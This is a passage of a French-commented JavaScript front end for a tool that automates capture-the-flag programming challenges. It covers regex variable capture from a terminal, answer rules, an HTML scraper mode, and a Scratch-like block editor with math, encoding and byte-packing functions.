  return s.split(/(-?\d+)/).map((p, i) => i % 2 ? "-?\\d+" : escapeRe(p).replace(/\s+/g, "\\s+")).join("");
}
function buildVarRegex(line, start, end) {
  // un double-clic sélectionne souvent l'espace qui suit : on le retire
  while (start < end && /\s/.test(line[start])) start++;
  while (end > start && /\s/.test(line[end - 1])) end--;
  // un nombre sélectionné à moitié : on prend le nombre entier
  const isDigit = (c) => c >= "0" && c <= "9";
  if (/^\d/.test(line.slice(start, end)) || isDigit(line[start - 1] || "")) {
    while (start > 0 && isDigit(line[start - 1])) start--;
    while (end < line.length && isDigit(line[end])) end++;
    if (line[start - 1] === "-" && !isDigit(line[start - 2] || "")) start--;
  }
  const sel = line.slice(start, end);
  let core;
  if (/^-?\d+$/.test(sel)) core = "(-?\\d+)";
  else if (/^-?\d*\.\d+$/.test(sel)) core = "(-?\\d+(?:\\.\\d+)?)";
  else if (/^(0x)?[0-9a-fA-F]+$/.test(sel)) core = "((?:0x)?[0-9a-fA-F]+)";
  else if (/^[-+*/x×÷%^]$/.test(sel)) core = "([-+*/x×÷%^])";
  else if (/^\S+$/.test(sel)) core = "(\\S+)";
  else core = "(.+?)";
  let pre = line.slice(Math.max(0, start - 24), start);
  if (start > 24) pre = pre.replace(/^\S*\s/, "");       // commence sur un mot entier
  let post = line.slice(end, end + 12);
  if (end + 12 < line.length) post = post.replace(/\s\S*$/, "");
  // pas de contexte après un groupe paresseux : il ne prendrait rien
  if (core === "(.+?)" && !post) core = "(.+)";
  return { regex: genericRe(pre) + core + genericRe(post), value: sel, trigger: genericRe(sel) };
}
function selectionInLine() {
  const sel = window.getSelection();
  if (!sel || sel.isCollapsed || !sel.rangeCount) return null;
  const range = sel.getRangeAt(0);
  const term = $("#pwn-terminal");
  const startEl = (range.startContainer.nodeType === 1 ? range.startContainer : range.startContainer.parentElement)?.closest(".recv");
  const endEl = (range.endContainer.nodeType === 1 ? range.endContainer : range.endContainer.parentElement)?.closest(".recv");
  if (!startEl || startEl !== endEl || !term.contains(startEl)) return null;
  const pre = document.createRange();
  pre.selectNodeContents(startEl);
  pre.setEnd(range.startContainer, range.startOffset);
  const start = pre.toString().length;
  const text = sel.toString();
  if (!text.trim() || text.includes("\n")) return null;
  return { line: startEl.textContent, start, end: start + text.length, rect: range.getBoundingClientRect() };
}
function nextVarName(rule) { return PWN_VAR_NAMES.find(n => !rule.vars.some(v => v.name === n)) || `v${rule.vars.length}`; }
let pwnPending = null;
$("#pwn-terminal").addEventListener("mouseup", () => {
  setTimeout(() => {
    const pop = $("#pwn-sel-pop");
    const s = selectionInLine();
    if (!s) { pop.style.display = "none"; pwnPending = null; return; }
    pwnPending = buildVarRegex(s.line, s.start, s.end);
    const rule = activeRule();
    const n = pwn.active + 1;
    pop.innerHTML = `
      <button type="button" data-act="var">${ic("variable")}variable <b>${nextVarName(rule)}</b> <span class="muted">= ${escapeHtml(pwnPending.value.slice(0, 28))}</span></button>
      <button type="button" data-act="trigger">${ic("crosshair")}déclencheur de la règle ${n} <span class="muted">« ${escapeHtml(s.line.slice(s.start, s.end).trim().slice(0, 20))} »</span></button>
      <button type="button" data-act="newrule">${ic("list-plus")}nouvelle règle avec ce déclencheur</button>`;
    pop.style.display = "flex";
    pop.style.left = Math.min(window.innerWidth - 340, Math.max(8, s.rect.left)) + "px";
    pop.style.top = Math.min(window.innerHeight - 130, s.rect.bottom + 8) + "px";
  }, 0);
});
document.addEventListener("mousedown", (e) => {
  if (!e.target.closest("#pwn-sel-pop") && !e.target.closest("#pwn-terminal")) $("#pwn-sel-pop").style.display = "none";
});
document.addEventListener("scroll", (e) => { if (!e.target.closest?.("#pwn-sel-pop")) $("#pwn-sel-pop").style.display = "none"; }, true);
$("#pwn-sel-pop").addEventListener("click", (e) => {
  const b = e.target.closest("button[data-act]");
  if (!b || !pwnPending) return;
  const act = b.dataset.act;
  if (act === "newrule") { pwn.rules.push(newPwnRule()); pwn.active = pwn.rules.length - 1; }
  const rule = activeRule();
  if (act === "var") {
    const name = nextVarName(rule);
    rule.vars.push({ name, regex: pwnPending.regex, all: false });
    // première variable = la réponse ; la deuxième propose a × b (modifiable)
    if (!rule.blockTree) rule.blockTree = { t: "var", name };
    else if (rule.vars.length === 2 && rule.blockTree.t === "var" && rule.blockTree.name === rule.vars[0].name)
      rule.blockTree = { t: "op", op: "*", a: rule.blockTree, b: { t: "var", name } };
    blkSyncFromTree(rule);
    showToast(`Variable <b>${name}</b> ajoutée à la règle ${pwn.active + 1}.`, 2200, "ok");
  } else {
    rule.trigger = pwnPending.trigger;
    showToast(`Déclencheur de la règle ${pwn.active + 1} : <code>${escapeHtml(rule.trigger)}</code>`, 2500, "ok");
  }
  $("#pwn-sel-pop").style.display = "none";
  window.getSelection()?.removeAllRanges();
  pwnPending = null;
  renderPwnRules(); pwnSave(); schedulePwnPreview();
});

// ── rendu des règles ──
function jsMatches(regex, text, all) {
  if (!regex) return { error: "regex vide" };
  let re;
  try { re = new RegExp(regex, "g"); } catch (e) { return { error: "regex invalide (JS)" }; }
  const out = [];
  let m, guard = 0;
  while ((m = re.exec(text)) && guard++ < 100000) { out.push(m.length > 1 ? m[1] : m[0]); if (m[0] === "") re.lastIndex++; }
  if (!out.length) return { none: true };
  return { value: all ? `[${out.length}] ` + out.join(", ") : out[out.length - 1] };
}
// Couleur par variable (même ordre que les lignes de variables de la règle).
const PWN_VAR_COLORS = ["var(--ink-blue)", "var(--ink-pink)", "var(--ink-orange)", "var(--ink-aqua)", "var(--ink-yellow)", "var(--accent-3)"];
function pwnVarColor(i) { return PWN_VAR_COLORS[i % PWN_VAR_COLORS.length]; }
// Surligne dans un texte ce que capturent les regex des variables, nom dessous.
function highlightVars(text, vars) {
  const hits = [];
  vars.forEach((v, i) => {
    if (!v.name || !v.regex) return;
    let re; try { re = new RegExp(v.regex, "gd"); } catch { return; }
    let m, guard = 0;
    while ((m = re.exec(text)) && guard++ < 10000) {
      const span = (m.indices && m.indices[1]) ? m.indices[1] : m.indices[0];
      if (span && span[1] > span[0]) hits.push({ s: span[0], e: span[1], name: v.name, color: pwnVarColor(i) });
      if (m[0] === "") re.lastIndex++;
    }
  });
  hits.sort((a, b) => a.s - b.s || (b.e - b.s) - (a.e - a.s));
  const chosen = []; let last = -1;
  for (const h of hits) { if (h.s >= last) { chosen.push(h); last = h.e; } }
  let html = "", pos = 0;
  for (const h of chosen) {
    html += escapeHtml(text.slice(pos, h.s));
    html += `<span class="rx-chunk" style="--rc:${h.color}"><span class="rx-hit">${escapeHtml(text.slice(h.s, h.e))}</span><span class="rx-tag">${escapeHtml(h.name)}</span></span>`;
    pos = h.e;
  }
  html += escapeHtml(text.slice(pos));
  return { html, count: chosen.length };
}
// Vue de la réponse : « blocks », « text » (formule) ou « python » (script).
function pwnView(r) { return r.mode === "scraper" ? "scraper" : r.mode === "script" ? "python" : r.useBlocks === false ? "text" : "blocks"; }
const SCRAPER_DEFAULT_DETECT = '\\{"url".*\\}\\s*$';
const SCRAPER_DEFAULT_FORMAT = '{"solution": "%s"}';
function scraperFieldsHtml(r) {
  return `
    <div class="pr-scraper">
      <p class="muted prs-hint">Pour les challenges « question JSON → requête HTTP → réponse ». Le <b>déclencheur</b> ci-dessus est la regex qui repère la question (par défaut <code>{"url"…}</code>). L'app fait le GET, analyse le HTML et renvoie la réponse au format ci-dessous.</p>
      <div class="prs-row">
        <label>N° de salle <input class="prs-room" value="${escapeHtml(r.room || "")}" placeholder="auto (déduit de l'hôte ctfNN)" spellcheck="false"></label>
        <label>Timeout HTTP (s) <input type="number" class="prs-timeout" value="${r.http_timeout || 5}" min="1" max="60"></label>
      </div>
      <label class="prs-fmt">Format de réponse <input class="prs-format" value="${escapeHtml(r.solution_format || SCRAPER_DEFAULT_FORMAT)}" spellcheck="false" title="%s est remplacé par la solution ; le format par défaut produit un vrai JSON échappé"></label>
      <div class="prs-tester">
        <div class="pr-sec-t">Tester <span class="muted">— colle une question JSON ; l'app fait la requête et montre la réponse sans l'envoyer</span></div>
        <textarea class="prs-qjson" rows="3" spellcheck="false" placeholder='{"url": "http://ctfXX.root-me.org:8000/web-serveur/...", "question": "What&apos;s the page title?", "cookie": {"random": "123"}}'></textarea>
        <button type="button" class="prs-test-btn">${ic("crosshair")}Tester cette question</button>
        <div class="prs-test-out output" style="display:none"></div>
      </div>
    </div>`;
}
function renderPwnRules() {
  activeRule();
  pwn.rules.forEach(blkInitSync);
  const box = $("#pwn-rules");
  box.innerHTML = pwn.rules.map((r, i) => {
    const view = pwnView(r);
    const scraper = view === "scraper";
    const custom = r.scriptCustom;
    return `
    <div class="pwn-rule${i === pwn.active ? " active" : ""}${r.enabled === false ? " disabled" : ""}" data-i="${i}">
      <div class="pr-head">
        <span class="pr-num">Règle ${i + 1}</span>
        <input class="pr-trigger" value="${escapeHtml(r.trigger)}" placeholder="déclencheur (regex) -- vide = toujours" spellcheck="false" title="la règle ne s'applique que si le texte reçu contient ceci">
        <span class="pr-match muted"></span>
        <label class="inline-check" title="décocher pour ignorer cette règle"><input type="checkbox" class="pr-enabled" ${r.enabled === false ? "" : "checked"}></label>
        ${pwn.rules.length > 1 ? `<button type="button" class="pr-up btn-link" title="monter (priorité)" aria-label="monter">${ic("arrow-up")}</button><button type="button" class="pr-del btn-link" title="supprimer la règle" aria-label="supprimer la règle">${ic("x")}</button>` : ""}
      </div>
      ${scraper ? "" : `<div class="pr-sec-t">Variables <span class="muted">— sélectionne un nombre ou un mot dans le terminal pour en ajouter une</span></div>
      <div class="pwn-vars">${r.vars.length ? r.vars.map((v, j) => {
        const showRx = v.showRx || !v.regex;
        return `
        <div class="pwn-var" data-j="${j}" style="--rc:${pwnVarColor(j)}">
          <input class="pv-name" value="${escapeHtml(v.name)}" maxlength="16" spellcheck="false" title="nom de la variable — même couleur que son surlignage dans le terminal (Tester les regex)" aria-label="nom de la variable">
          <span class="pv-eq">=</span>
          <span class="pv-val muted">…</span>
          <select class="pv-which" title="si la question contient plusieurs fois ce motif">
            <option value="last"${v.all ? "" : " selected"}>la dernière trouvée</option>
            <option value="all"${v.all ? " selected" : ""}>toutes (liste)</option>
          </select>
          <select class="pv-format" title="transformer la valeur capturée">${PWN_FORMATS.map(([val, lab]) => `<option value="${val}"${(v.format || "") === val ? " selected" : ""}>${escapeHtml(lab)}</option>`).join("")}</select>
          <button type="button" class="pv-rxbtn btn-link${showRx ? " on" : ""}" title="voir ou modifier la regex (générée toute seule)" aria-expanded="${showRx}">regex</button>
          <button type="button" class="pv-del btn-link" title="supprimer la variable" aria-label="supprimer">${ic("x")}</button>
          ${showRx ? `<input class="pv-regex" value="${escapeHtml(v.regex)}" placeholder="regex avec un groupe ( ), ex : font (\\d+)" spellcheck="false" aria-label="regex de ${escapeHtml(v.name)}">` : ""}
        </div>`; }).join("") : `<div class="muted pwn-vars-empty">Aucune variable : sélectionne un nombre ou un mot dans le terminal.</div>`}
      </div>
      <div class="pr-var-actions">
        <button type="button" class="pr-regtest" title="Ouvre une nouvelle connexion, récupère ce que le serveur envoie et surligne dans le terminal ce que capturent les variables de cette règle">${ic("crosshair")}Tester les variables</button>
        <button type="button" class="pr-addvar btn-link">+ variable écrite à la main</button>
      </div>`}
      <div class="pr-sec-t">${scraper ? "Réponse — Scraper HTML" : "Réponse"}</div>
      <div class="pr-mode">
        <div class="pr-build" role="tablist">
          <button type="button" class="pr-view-btn${view === "blocks" ? " on" : ""}" data-view="blocks">Blocs</button>
          <button type="button" class="pr-view-btn${view === "text" ? " on" : ""}" data-view="text">Formule</button>
          <button type="button" class="pr-view-btn${view === "python" ? " on" : ""}" data-view="python">Python</button>
          <button type="button" class="pr-view-btn${view === "scraper" ? " on" : ""}" data-view="scraper" title="résoudre un challenge « question JSON → scraping HTML » (Root-Me Apprentice Scrapper)">Scraper HTML</button>
        </div>
        <span class="pr-sync muted" title="les trois vues montrent la même réponse">${custom || scraper ? "" : "blocs, formule et Python synchronisés"}</span>
        <label class="inline-check" style="margin-left:auto" title="ajouter un retour à la ligne après la réponse"><input type="checkbox" class="pr-newline" ${r.newline === false ? "" : "checked"}> + \\n</label>
      </div>
      ${custom && view !== "python" && !scraper ? `<div class="pr-custom">Ton script Python contient du code que les blocs ne savent pas afficher : il n'est pas utilisé dans cette vue. <button type="button" class="btn-link pr-overwrite">remplacer le script par cette réponse</button></div>` : ""}
      ${scraper ? scraperFieldsHtml(r)
        : view === "python"
        ? `<textarea class="pr-script" rows="${Math.max(5, (r.script || "").split("\n").length + 1)}" spellcheck="false">${escapeHtml(r.script || "")}</textarea>
           <div class="pr-script-state${custom ? " custom" : ""}">${custom ? "Code Python libre : les blocs ne peuvent pas l'afficher. Ils reprendront dès que le script reviendra à la forme « return … »." : "Les blocs et la formule suivent ce script en direct."}</div>`
        : view === "blocks"
          ? `<div class="pr-blocks-editor"></div>`
          : `${r.vars.some(v => v.name) ? `<div class="pr-blocks"><span class="muted">Insérer :</span>${r.vars.filter(v => v.name).map(v => `<button type="button" class="pwn-block" data-block="${escapeHtml(v.name)}">${escapeHtml(v.name)}</button>`).join("")}</div>` : ""}<input class="pr-formula" value="${escapeHtml(r.formula)}" placeholder="ex : a*b   op(a,o,b)   calc(e)   rev(w)   hex(a)" autocomplete="off" spellcheck="false"><div class="pr-formula-state muted"></div>`}
      <div class="pr-chips-slot"></div>
    </div>`; }).join("");
  box.querySelectorAll(".pwn-rule").forEach(card => {
    const i = parseInt(card.dataset.i, 10);
    const r = pwn.rules[i];
    card.addEventListener("focusin", () => setActiveRule(i));
    card.addEventListener("mousedown", () => setActiveRule(i));
    const on = (sel, ev, fn) => card.querySelectorAll(sel).forEach(el => el.addEventListener(ev, fn));
    on(".pr-trigger", "input", (e) => { r.trigger = e.target.value; pwnSave(); schedulePwnPreview(); });
    on(".pr-enabled", "change", (e) => { r.enabled = e.target.checked; card.classList.toggle("disabled", !r.enabled); pwnSave(); schedulePwnPreview(); });
    on(".pr-del", "click", () => { pwn.rules.splice(i, 1); pwn.active = Math.max(0, pwn.active - (pwn.active >= i ? 1 : 0)); renderPwnRules(); pwnSave(); schedulePwnPreview(); });
    on(".pr-up", "click", () => { if (i > 0) { [pwn.rules[i - 1], pwn.rules[i]] = [pwn.rules[i], pwn.rules[i - 1]]; pwn.active = i - 1; renderPwnRules(); pwnSave(); schedulePwnPreview(); } });
    on(".pr-addvar", "click", () => { r.vars.push({ name: nextVarName(r), regex: "", all: false, showRx: true }); blkSyncFromTree(r); renderPwnRules(); pwnSave(); $$(`.pwn-rule[data-i="${i}"] .pv-regex`).pop()?.focus(); });
    on(".pr-regtest", "click", (e) => { setActiveRule(i); pwnRegTest(e.currentTarget, i); });
    on(".pr-view-btn", "click", (e) => {
      const v = e.currentTarget.dataset.view;
      r.mode = v === "python" ? "script" : v === "scraper" ? "scraper" : "formula";
      if (v !== "python" && v !== "scraper") r.useBlocks = v === "blocks";
      if (v === "scraper" && !(r.trigger || "").trim()) r.trigger = SCRAPER_DEFAULT_DETECT;
      renderPwnRules(); pwnSave(); schedulePwnPreview();
    });
    on(".prs-room", "input", (e) => { r.room = e.target.value; pwnSave(); });
    on(".prs-timeout", "input", (e) => { r.http_timeout = parseFloat(e.target.value) || 5; pwnSave(); });
    on(".prs-format", "input", (e) => { r.solution_format = e.target.value; pwnSave(); });
    on(".prs-test-btn", "click", (e) => pwnScraperTest(card, r, e.currentTarget));
    on(".pr-overwrite", "click", () => { r.scriptCustom = false; blkSyncFromTree(r); renderPwnRules(); pwnSave(); schedulePwnPreview(); });
    on(".pr-newline", "change", (e) => { r.newline = e.target.checked; pwnSave(); schedulePwnPreview(); });
    // Formule tapée : les blocs (et le script) suivent quand elle est lisible.
    const formulaState = card.querySelector(".pr-formula-state");
    const onFormula = (val) => {
      r.formula = val;
      const p = blkParse(val, "formula");
      if (p.ok) { r.blockTree = p.node; if (!r.scriptCustom) r.script = blkGenScript(r); }
      if (formulaState) formulaState.textContent = p.ok ? "" : "les blocs ne suivent pas cette formule (syntaxe non reconnue)";
      pwnSave(); schedulePwnPreview();
    };
    on(".pr-formula", "input", (e) => onFormula(e.target.value));
    on(".pr-formula", "keydown", (e) => { if (e.key === "Enter") { e.preventDefault(); $("#btn-pwn-send-result").click(); } });
    on(".pwn-block", "mousedown", (e) => e.preventDefault());  // garde le focus dans la formule
    on(".pwn-block", "click", (e) => {
      const name = e.currentTarget.dataset.block;
      const f = card.querySelector(".pr-formula");
      if (!f) return;
      const st = f.selectionStart ?? f.value.length, en = f.selectionEnd ?? f.value.length;
      f.value = f.value.slice(0, st) + name + f.value.slice(en);
      const pos = st + name.length;
      f.focus(); f.setSelectionRange(pos, pos);
      onFormula(f.value);
    });
    // Script tapé : s'il garde la forme « return … », blocs et formule suivent.
    on(".pr-script", "input", (e) => {
      r.script = e.target.value;
      const p = blkParseScript(r.script);
      const wasCustom = r.scriptCustom;
      r.scriptCustom = !p.ok;
      if (p.ok) { r.blockTree = p.node; const c = compileBlock(r.blockTree); if (c.ok) r.formula = c.s; }
      if (wasCustom !== r.scriptCustom) {
        const st = card.querySelector(".pr-script-state");
        st.classList.toggle("custom", r.scriptCustom);
        st.textContent = r.scriptCustom ? "Code Python libre : les blocs ne peuvent pas l'afficher. Ils reprendront dès que le script reviendra à la forme « return … »." : "Les blocs et la formule suivent ce script en direct.";
        card.querySelector(".pr-sync").textContent = r.scriptCustom ? "" : "blocs, formule et Python synchronisés";
      }
      pwnSave(); schedulePwnPreview();
    });
    on(".pr-script", "keydown", (e) => {      // Tab = 4 espaces dans le script
      if (e.key === "Tab") { e.preventDefault(); const t = e.target, p = t.selectionStart; t.setRangeText("    ", p, t.selectionEnd, "end"); t.dispatchEvent(new Event("input")); }
    });
    card.querySelectorAll(".pwn-var").forEach(row => {
      const j = parseInt(row.dataset.j, 10);
      row.querySelector(".pv-name").addEventListener("input", (e) => { r.vars[j].name = e.target.value.trim(); blkSyncFromTree(r); pwnSave(); schedulePwnPreview(); });
      row.querySelector(".pv-name").addEventListener("change", () => renderPwnRules());   // palette des blocs à jour
      row.querySelector(".pv-regex")?.addEventListener("input", (e) => { r.vars[j].regex = e.target.value; pwnSave(); schedulePwnPreview(); });
      row.querySelector(".pv-which").addEventListener("change", (e) => { r.vars[j].all = e.target.value === "all"; pwnSave(); schedulePwnPreview(); });
      row.querySelector(".pv-format").addEventListener("change", (e) => { r.vars[j].format = e.target.value; pwnSave(); schedulePwnPreview(); });
      row.querySelector(".pv-rxbtn").addEventListener("click", () => {
        const v = r.vars[j]; v.showRx = !(v.showRx || !v.regex);
        renderPwnRules(); pwnSave();
        if (v.showRx) $(`.pwn-rule[data-i="${i}"] .pwn-var[data-j="${j}"] .pv-regex`)?.focus();
      });
      row.querySelector(".pv-del").addEventListener("click", () => { r.vars.splice(j, 1); blkSyncFromTree(r); renderPwnRules(); pwnSave(); schedulePwnPreview(); });
    });
    if (pwnView(r) === "blocks") renderBlockEditor(card, r);
  });
  placePwnChips();
  updatePwnRuleValues();
}
function setActiveRule(i) {
  if (pwn.active === i) return;
  pwn.active = i;
  $$("#pwn-rules .pwn-rule").forEach(c => c.classList.toggle("active", parseInt(c.dataset.i, 10) === i));
  placePwnChips();
  pwnSave();
}
// Miroir JS des remises en forme de prog_rules.py, pour l'aperçu de la valeur.
function applyPwnFormat(val, fmt) {
  if (!fmt || val == null) return val;
  try {
    switch (fmt) {
      case "base64": return btoa(unescape(encodeURIComponent(val)));
      case "base64_decode": return decodeURIComponent(escape(atob(val)));
      case "hex": return Array.from(new TextEncoder().encode(val)).map(b => b.toString(16).padStart(2, "0")).join("");
      case "unhex": return (val.replace(/\s/g, "").match(/../g) || []).map(h => String.fromCharCode(parseInt(h, 16))).join("") || val;
      case "reverse": return val.split("").reverse().join("");
      case "upper": return val.toUpperCase();
      case "lower": return val.toLowerCase();
      case "strip": return val.trim();
      case "int": { const m = String(val).match(/-?\d+/); return m ? m[0] : val; }
      case "urlenc": return encodeURIComponent(val);
      case "urldec": return decodeURIComponent(val);
      default: return val;
    }
  } catch { return val; }
}
function updatePwnRuleValues() {
  const text = pwnSource();
  $$("#pwn-rules .pwn-rule").forEach(card => {
    const r = pwn.rules[parseInt(card.dataset.i, 10)];
    if (!r) return;
    const m = card.querySelector(".pr-match");
    if (!r.trigger) { m.textContent = ""; m.className = "pr-match muted"; }
    else {
      let ok = false, bad = false;
      try { ok = new RegExp(r.trigger).test(text); } catch { bad = true; }
      m.innerHTML = bad ? "regex ?" : ic(ok ? "check" : "x");
      m.className = "pr-match " + (bad || !ok ? "bad" : "good");
      m.title = bad ? "regex invalide" : ok ? "correspond à la dernière question" : "ne correspond pas à la dernière question";
    }
    card.querySelectorAll(".pwn-var").forEach(row => {
      const v = r.vars[parseInt(row.dataset.j, 10)];
      const el = row.querySelector(".pv-val");
      if (!text.trim()) { el.className = "pv-val muted"; el.textContent = "connecte-toi pour voir sa valeur"; el.title = ""; return; }
      const res = jsMatches(v.regex, text, v.all);
      el.className = "pv-val" + (res.error || res.none ? " bad" : "");
      const shown = res.error === "regex vide" ? "pas encore de regex : clique « regex »"
        : res.error ? "regex invalide : clique « regex » pour la corriger"
        : res.none ? "introuvable dans la dernière question" : applyPwnFormat(res.value, v.format);
      el.textContent = (!res.error && !res.none && shown.length > 90) ? shown.slice(0, 90) + "…" : shown;
      el.title = shown || "";
    });
  });
}

// ══ Blocs façon Scratch : on compose la formule en emboîtant des blocs ══
// Opérateurs binaires : [symbole Python, libellé, catégorie de la palette].
// (« ^ » n'est pas proposé : le moteur le lit comme une puissance ; ou exclusif = bloc xor.)
const BLK_OPS = [
  ["+", "+", "calc"], ["-", "−", "calc"], ["*", "×", "calc"], ["/", "÷", "calc"], ["//", "÷ entier", "calc"],
  ["%", "modulo", "calc"], ["**", "puissance", "calc"],
  ["==", "égal", "logic"], ["!=", "différent", "logic"], ["<", "<", "logic"], [">", ">", "logic"],
  ["<=", "≤", "logic"], [">=", "≥", "logic"], ["and", "et", "logic"], ["or", "ou", "logic"],
  ["&", "et (bits)", "logic"], ["|", "ou (bits)", "logic"], ["<<", "décalage ←", "logic"], [">>", "décalage →", "logic"],
];
// Catégories de la palette (onglets façon Scratch).
const BLK_CATS = [
  ["base", "Variables"], ["calc", "Calcul"], ["nums", "Nombres"], ["bases", "Bases"],
  ["text", "Texte & listes"], ["enc", "Encodage & crypto"], ["bytes", "Octets"], ["logic", "Logique"],
];
// Fonctions du moteur (calc.py / calc_helpers.py) : [nom, trous, libellé, catégorie].
// Un trou suffixé « ? » est facultatif : laissé vide, il n'est pas envoyé.
const BLK_FUNCS = [
  ["calc", ["texte"], "calculer le texte", "calc"], ["op", ["a", "opérateur", "b"], "opérateur lu", "calc"],
  ["abs", ["x"], "valeur absolue", "calc"], ["round", ["x", "décimales?"], "arrondi", "calc"],
  ["floor", ["x"], "partie entière ↓", "calc"], ["ceil", ["x"], "partie entière ↑", "calc"],
  ["sqrt", ["x"], "racine carrée", "calc"], ["isqrt", ["x"], "racine entière", "calc"], ["cbrt", ["x"], "racine cubique", "calc"],
  ["iroot", ["x", "k"], "racine k-ième", "calc"], ["pow", ["x", "y", "modulo?"], "puissance (mod)", "calc"],
  ["invmod", ["a", "m"], "inverse modulaire", "calc"], ["gcd", ["a", "b"], "pgcd", "calc"], ["lcm", ["a", "b"], "ppcm", "calc"],
  ["min", ["a", "b"], "min", "calc"], ["max", ["a", "b"], "max", "calc"], ["sum", ["liste"], "somme", "calc"],
  ["prod", ["liste"], "produit", "calc"], ["mean", ["liste"], "moyenne", "calc"], ["median", ["liste"], "médiane", "calc"],
  ["factorial", ["n"], "factorielle", "calc"], ["comb", ["n", "k"], "combinaisons", "calc"], ["perm", ["n", "k"], "arrangements", "calc"],
  ["divmod", ["a", "b"], "quotient, reste", "calc"], ["log", ["x", "base?"], "log", "calc"], ["log2", ["x"], "log2", "calc"],
  ["log10", ["x"], "log10", "calc"], ["exp", ["x"], "exp", "calc"],

  ["isprime", ["n"], "est premier ?", "nums"], ["nextprime", ["n"], "premier suivant", "nums"], ["prevprime", ["n"], "premier précédent", "nums"],
  ["factor", ["n"], "facteurs premiers", "nums"], ["phi", ["n"], "indicatrice d'Euler", "nums"], ["divisors", ["n"], "diviseurs", "nums"],
  ["fib", ["n"], "fibonacci", "nums"], ["digits", ["n"], "somme des chiffres", "nums"], ["crt", ["restes", "modules"], "restes chinois", "nums"],
  ["words2num", ["texte"], "mots → nombre", "nums"], ["num2words", ["n"], "nombre → mots", "nums"],
  ["roman", ["n"], "nombre → romain", "nums"], ["unroman", ["texte"], "romain → nombre", "nums"],

  ["hex", ["n"], "en hexa", "bases"], ["bin", ["n"], "en binaire", "bases"], ["oct", ["n"], "en octal", "bases"],
  ["tobase", ["n", "base"], "vers base", "bases"], ["frombase", ["texte", "base"], "depuis base", "bases"],
  ["fromhex", ["texte"], "hexa → nombre", "bases"], ["frombin", ["texte"], "binaire → nombre", "bases"],
  ["int", ["x", "base?"], "en nombre", "bases"], ["zfill", ["texte", "longueur"], "compléter de 0", "bases"],
  ["chr", ["code"], "code → caractère", "bases"], ["ord", ["caractère"], "caractère → code", "bases"],
  ["tobin8", ["texte"], "texte → binaire 8 bits", "bases"], ["frombin8", ["bits"], "binaire 8 bits → texte", "bases"],
  ["texthex", ["texte"], "texte → hexa", "bases"], ["unhextext", ["hexa"], "hexa → texte", "bases"],

  ["nums", ["texte"], "les nombres", "text"], ["floats", ["texte"], "les décimaux", "text"], ["words", ["texte"], "les mots", "text"],
  ["__idx", ["liste", "position"], "élément n°", "text"], ["len", ["x"], "longueur", "text"],
  ["rev", ["texte"], "inverser", "text"], ["upper", ["texte"], "MAJUSCULES", "text"], ["lower", ["texte"], "minuscules", "text"],
  ["title", ["texte"], "Capitales", "text"], ["strip", ["texte"], "sans espaces autour", "text"],
  ["replace", ["texte", "chercher", "remplacer"], "remplacer", "text"], ["split", ["texte", "séparateur?"], "découper", "text"],
  ["join", ["liste", "séparateur?"], "joindre", "text"], ["count", ["texte", "motif"], "compter", "text"],
  ["sorted", ["liste", "décroissant?"], "trier", "text"], ["reversed", ["liste"], "liste inversée", "text"],
  ["unique", ["liste"], "sans doublons", "text"], ["mode", ["liste"], "le plus fréquent", "text"],
  ["str", ["x"], "en texte", "text"], ["num", ["texte"], "texte → nombre", "text"],

  ["b64", ["texte"], "base64", "enc"], ["unb64", ["texte"], "dé-base64", "enc"], ["b32", ["texte"], "base32", "enc"],
  ["unb32", ["texte"], "dé-base32", "enc"], ["b85", ["texte"], "base85", "enc"], ["unb85", ["texte"], "dé-base85", "enc"],
  ["urlenc", ["texte"], "URL encode", "enc"], ["urldec", ["texte"], "URL decode", "enc"],
  ["morse", ["texte"], "texte → morse", "enc"], ["unmorse", ["morse"], "morse → texte", "enc"],
  ["rot13", ["texte"], "rot13", "enc"], ["rot47", ["texte"], "rot47", "enc"], ["caesar", ["texte", "décalage"], "césar", "enc"],
  ["atbash", ["texte"], "atbash", "enc"], ["vigenere", ["texte", "clé", "déchiffrer?"], "vigenère", "enc"],
  ["xorstr", ["texte", "clé"], "xor texte", "enc"],
  ["md5", ["texte"], "md5", "enc"], ["sha1", ["texte"], "sha1", "enc"], ["sha256", ["texte"], "sha256", "enc"],
  ["sha512", ["texte"], "sha512", "enc"], ["crc32", ["texte"], "crc32", "enc"],

  ["p8", ["x", "endian?"], "p8", "bytes"], ["p16", ["x", "endian?"], "p16", "bytes"], ["p32", ["x", "endian?"], "p32", "bytes"],
  ["p64", ["x", "endian?"], "p64", "bytes"], ["u32", ["octets", "endian?"], "u32", "bytes"], ["u64", ["octets", "endian?"], "u64", "bytes"],
  ["unhex", ["hexa"], "hexa → octets", "bytes"], ["enhex", ["octets"], "octets → hexa", "bytes"],
  ["tobytes", ["texte"], "texte → octets", "bytes"], ["text", ["octets"], "octets → texte", "bytes"],
  ["cyclic", ["n"], "motif cyclique", "bytes"], ["cyclic_find", ["x"], "position dans le motif", "bytes"],

  ["xor", ["a", "b"], "ou exclusif (xor)", "logic"], ["__if", ["condition", "alors", "sinon"], "si … alors … sinon", "logic"],
];
const BLK_FUNC_BY = Object.fromEntries(BLK_FUNCS.map(f => [f[0], f]));
const BLK_OP_SYMS = new Set(BLK_OPS.map(o => o[0]));

// Arbre de blocs -> chaîne de formule (celle que le moteur Python évalue).
function compileBlock(node) {
  if (!node) return { ok: false };
  if (node.t === "var") return node.name ? { ok: true, s: node.name } : { ok: false };
  if (node.t === "num") { const v = String(node.val ?? "").trim(); return (v !== "" && !isNaN(Number(v))) ? { ok: true, s: v } : { ok: false }; }
  if (node.t === "str") return { ok: true, s: JSON.stringify(node.val ?? "") };
  if (node.t === "op") {
    if (!BLK_OP_SYMS.has(node.op)) return { ok: false };
    const a = compileBlock(node.a), b = compileBlock(node.b);
    return (a.ok && b.ok) ? { ok: true, s: `(${a.s} ${node.op} ${b.s})` } : { ok: false };
  }
  if (node.t === "fn") {
    const def = BLK_FUNC_BY[node.fn];
    const labels = def ? def[1] : [];
    const args = (node.args || []).slice();
    // trous facultatifs vides en fin de liste : on ne les envoie pas
    while (args.length && !args[args.length - 1] && String(labels[args.length - 1] || "").endsWith("?")) args.pop();
    const p = args.map(compileBlock);
    if (!p.every(x => x.ok)) return { ok: false };
    const s = p.map(x => x.s);
    if (node.fn === "__idx") return s.length === 2 ? { ok: true, s: `${s[0]}[${s[1]}]` } : { ok: false };
    if (node.fn === "__if") return s.length === 3 ? { ok: true, s: `(${s[1]} if ${s[0]} else ${s[2]})` } : { ok: false };
    if (!/^[A-Za-z_]\w*$/.test(node.fn || "")) return { ok: false };
    return { ok: true, s: `${node.fn}(${s.join(", ")})` };
  }
  return { ok: false };
}
